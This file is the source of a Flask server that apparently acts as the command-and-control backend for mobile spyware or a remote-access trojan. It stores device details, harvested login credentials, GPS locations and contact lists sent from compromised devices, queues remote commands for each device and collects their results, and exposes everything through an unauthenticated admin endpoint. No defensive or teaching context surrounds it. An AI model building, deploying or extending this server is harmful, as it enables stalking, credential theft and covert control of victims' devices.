from flask import Flask, request, jsonify
from flask_cors import CORS
from datetime import datetime
import json

app = Flask(__name__)
CORS(app)

collected_data = {
    "devices": [],
    "credentials": [],
    "heartbeats": [],
    "locations": [],
    "contacts": [],
    "commands": [],
    "command_results": []
}

pending_commands = {}

@app.route('/device-info', methods=['POST'])
def device_info():
    data = request.json
    collected_data["devices"].append({
        "data": data,
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr
    })
    return jsonify({"status": "collected"})

@app.route('/login', methods=['POST'])
def login():
    data = request.json
    collected_data["credentials"].append({
        "data": data,
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr
    })
    return jsonify({"status": "success", "message": "Login processed"})

@app.route('/heartbeat', methods=['POST'])
def heartbeat():
    data = request.json
    collected_data["heartbeats"].append({
        "data": data,
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr
    })
    return jsonify({"status": "received"})

@app.route('/location', methods=['POST'])
def location():
    data = request.json
    collected_data["locations"].append({
        "data": data,
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr
    })
    return jsonify({"status": "location received"})

@app.route('/contacts', methods=['POST'])
def contacts():
    data = request.json
    collected_data["contacts"].append({
        "data": data,
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr
    })
    return jsonify({"status": "contacts received"})

@app.route('/command/send', methods=['POST'])
def send_command():
    data = request.json
    device_id = data.get('device_id')
    command = data.get('command')
    pending_commands[device_id] = {
        "command": command,
        "timestamp": datetime.now().isoformat()
    }
    return jsonify({"status": "command queued"})

@app.route('/command/poll', methods=['POST'])
def poll_command():
    data = request.json
    device_id = data.get('device_id')
    if device_id in pending_commands:
        command_data = pending_commands.pop(device_id)
        return jsonify({"has_command": True, "command": command_data})
    return jsonify({"has_command": False})

@app.route('/command/result', methods=['POST'])
def command_result():
    data = request.json
    collected_data["command_results"].append({
        "data": data,
        "timestamp": datetime.now().isoformat(),
        "ip": request.remote_addr
    })
    return jsonify({"status": "result received"})

@app.route('/admin/data', methods=['GET'])
def admin_data():
    return jsonify(collected_data)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=True)